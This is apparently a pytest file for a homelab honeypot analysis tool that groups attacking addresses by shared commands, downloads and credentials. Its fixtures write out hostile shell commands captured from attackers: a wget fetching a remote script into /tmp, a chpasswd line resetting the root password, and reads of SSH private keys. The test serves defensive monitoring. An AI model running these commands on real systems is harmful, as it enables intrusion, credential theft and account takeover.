"""python -m pytest apps/dagster/homelab (needs nothing but pytest)"""

import patterns as p


def ev(kind, **data):
    return {"type": kind, "at": None, "data": {"t_ms": "0", **data}}


def test_the_same_command_with_new_details_has_one_shape():
    same = [
        ("wget http://1.2.3.4/a.sh -O /tmp/x7Fq", "wget http://5.6.7.8/b.sh  -O /tmp/Lk2p"),
        ("printf check_933ee95ff3a5aa2d91d2b242134f8e99_x $((989*917+71))", "printf check_0123456789abcdef0123456789abcdef_x $((6*392+15))"),
        ('echo "root:hunter2"|chpasswd', 'echo "root:s3cret!"|chpasswd'),
        ("cat /root/.ssh/id", "cat /home/admin/.ssh/id"),
    ]
    for a, b in same:
        assert p.shape(a) == p.shape(b)
    assert p.shape("uname -a") != p.shape("uname -m")


def test_binaries_are_never_stored():
    assert p.clean("\x7fELF\x02\x01\x01\x00\x00") == p.BINARY
    assert p.clean("a\ufffdb\ufffdc\ufffd") == p.BINARY
    assert p.clean("ls\r\n\x1b[A") == "ls\r\n\x1b[A"
    assert p.clean("a\x00b") == "ab"
    assert len(p.clean("x" * 9000)) == p.MAX_TEXT


def test_signals():
    visit, commands, found = p.signals([
        ev("auth_attempt", method="password", username="root", password="x", success="true"),
        ev("command", line="uname -a", t_ms="10"),
        ev("command", line=p.BINARY, t_ms="20"),
        ev("download", url="http://9.9.9.9/k.php?a=RANDOM"),
        ev("download", url="https://ipinfo.io/org"),
        ev("forward_request", host="8.8.8.8", port="443"),
        ev("forward_request", host="9.9.9.9", port="2535"),
        ev("password_prompt", prompt="[sudo] password for admin:", input="theirs"),
        ev("password_prompt", prompt="chpasswd root", input="new"),
    ])
    assert visit["logged_in"] and commands == ["uname -a"]
    assert found == {("login", "root:x"), ("download_host", "9.9.9.9"), ("download", "9.9.9.9/k.php"),
                     ("relay", "9.9.9.9:2535"), ("set_password", "new")}


def test_weak_signals_never_link_alone():
    assert p.score({"network": 1, "login": 9, "client": 1}, 0, 0)[0] == 0
    assert p.score({"command": 1}, 0.2, 1)[0] < p.LINK_AT
    assert p.score({"command": 5}, 0.8, 5)[0] >= p.LINK_AT
    assert p.score({"download_host": 1}, 0, 0)[0] >= p.LINK_AT
    assert p.score({"command": 1, "network": 1}, 0, 1)[0] < p.LINK_AT


def test_words():
    assert p.why({"network": 1, "script": 2, "client": 1}) == "Same script \u00b7 Same network"
    assert p.goals(["nvidia-smi -q"], {"relay"}) == "Looks for graphics cards \u00b7 Tries to pass traffic through the server"
    assert p.goals(["uname -a"], {}) == "Looks around"


def test_group_names():
    assert p.group_name("Looks for graphics cards \u00b7 Tests whether the shell is real", set()) == "Shell Tester"
    assert p.group_name("Looks around", {"Shell Tester"}) == "Scout"
    assert p.group_name("Looks around", {"Scout"}) == "Scout 2"
    assert p.group_name("Looks for graphics cards", {"GPU Hunter 1", "GPU Hunter 2"}) == "GPU Hunter 3"
    assert p.group_name("Looks for graphics cards", {"GPU Hunter", "GPU Hunter 3"}) == "GPU Hunter 2"


def test_groups_join_through_others():
    assert p.groups([("a", "b"), ("c", "d"), ("b", "e")]) == [{"a", "b", "e"}, {"c", "d"}]


def test_a_small_group_keeps_its_links_dated_by_the_less_recent_address():
    people = [("10.0.0.3", 30), ("10.0.0.1", 20), ("10.0.0.2", 10)]
    pairs = [("10.0.0.1", "10.0.0.2", 0.9, {"script": 1}), ("10.0.0.1", "10.0.0.3", 0.7, {"server": 1})]
    assert p.shown_links(people, pairs) == [("10.0.0.1", "10.0.0.2", 0.9, {"script"}, 10),
                                            ("10.0.0.1", "10.0.0.3", 0.7, {"server"}, 20)]


def test_a_big_group_is_a_chain_from_newest_to_oldest_saying_what_each_two_share():
    people = [(f"10.0.0.{i}", 100 - i) for i in range(30)]
    pairs = [(f"10.0.0.{i}", f"10.0.0.{i + 1}", 0.8, {"script": 1}) for i in range(29)]
    pairs.append(("10.0.0.0", "10.0.0.29", 0.95, {"key": 1}))
    got = p.shown_links(people, pairs)
    assert len(got) == 29
    assert [(a, b) for a, b, *_ in got] == [(f"10.0.0.{i}", f"10.0.0.{i + 1}") for i in range(29)]
    assert got[0][3] == {"script"} and got[0][4] == 99 and got[-1][4] == 71
    # Any recent stretch stays linked: the 5 newest are joined by 4 lines all dated within it.
    assert [g[4] for g in got[:4]] == [99, 98, 97, 96]
